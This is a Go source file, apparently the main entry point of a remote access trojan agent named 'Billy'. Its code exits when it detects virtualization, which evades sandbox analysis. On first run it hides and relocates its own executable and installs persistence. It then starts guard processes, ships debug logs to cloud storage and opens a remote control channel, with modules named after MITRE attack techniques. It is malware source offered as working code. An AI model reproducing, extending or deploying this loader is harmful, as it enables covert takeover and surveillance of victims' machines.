package rat

import (
	"Billy/agent/internal/MITRE/guardprocesses"
	"Billy/agent/internal/MITRE/masquerading"
	"Billy/agent/internal/MITRE/persistence"
	"Billy/agent/internal/MITRE/virtualization"
	"Billy/agent/internal/config"
	"Billy/agent/internal/dependies"
	"Billy/agent/internal/i18n"
	"Billy/agent/internal/logger"
	"Billy/agent/internal/modcore"
	"Billy/pkg/constants"
	"Billy/pkg/settings"
	"context"
	"fmt"
	"io"
	"log/slog"
	"os"
	"path/filepath"
)

func Run() {
	if !virtualization.New().Check() {
		os.Exit(0)
	}

	if !persistence.New().CheckExists() {
		selfInstalling()
		os.Exit(0)
	}

	deps, err := initDeps()
	if err != nil {
		return
	}

	initLogger(deps)
	defer safetyExit(deps)

	guardprocesses.New().BackgroundTasks()

	ctx, cancel := context.WithCancel(context.Background())
	defer cancel()

	modCoreService := modcore.New(deps)

	if err := setLocale(deps); err != nil {
		slog.Info("Failed to set locale: " + err.Error())
	}

	slog.Info("Starting ModCore subsystem...")
	if err := modCoreService.Start(ctx); err != nil {
		slog.Error(fmt.Sprintf("Critical error in ModCore: %v", err))
	}
}

func initDeps() (*dependies.Dependies, error) {
	Config, err := config.Load()
	if err != nil {
		return nil, err
	}

	CloudStorage := Config.CloudStorageFactory(filepath.Join(constants.StorageRoot, Config.BranchPath), Config.CloudStorageToken)

	Settings := settings.NewSettings(CloudStorage, Config.EncryptionKeys)

	if err := Settings.Load(); err != nil {
		return nil, fmt.Errorf("failed to load settings: %w", err)
	}

	StorageLogger := logger.NewStorageWriter(Config, CloudStorage)

	ControlChannel := Config.ControlChannelFactory(Config.ControlChannelToken)

	deps := &dependies.Dependies{
		Config:         Config,
		CloudStorage:   CloudStorage,
		StorageLogger:  StorageLogger,
		Settings:       Settings,
		ControlChannel: ControlChannel,
	}
	return deps, nil
}

func initLogger(deps *dependies.Dependies) {

	multiOutput := io.MultiWriter(os.Stdout, deps.StorageLogger)

	logger.Init(logger.Config{
		Level:     slog.LevelDebug,
		AddSource: true,
		JSON:      false,
		Output:    multiOutput,
	})
}

func safetyExit(deps *dependies.Dependies) error {
	return deps.StorageLogger.Close()
}

func selfInstalling() error {
	currentPath, _ := os.Executable()

	if err := masquerading.New().MigrateAndHide(currentPath); err != nil {
		return err
	}

	return persistence.New().Setup()
}

func setLocale(deps *dependies.Dependies) error {
	s := deps.Settings.Get()

	if err := i18n.Init(i18n.DefaultTag); err != nil {
		return err
	}

	i18n.SetLanguage(s.General.Language)
	return nil
}
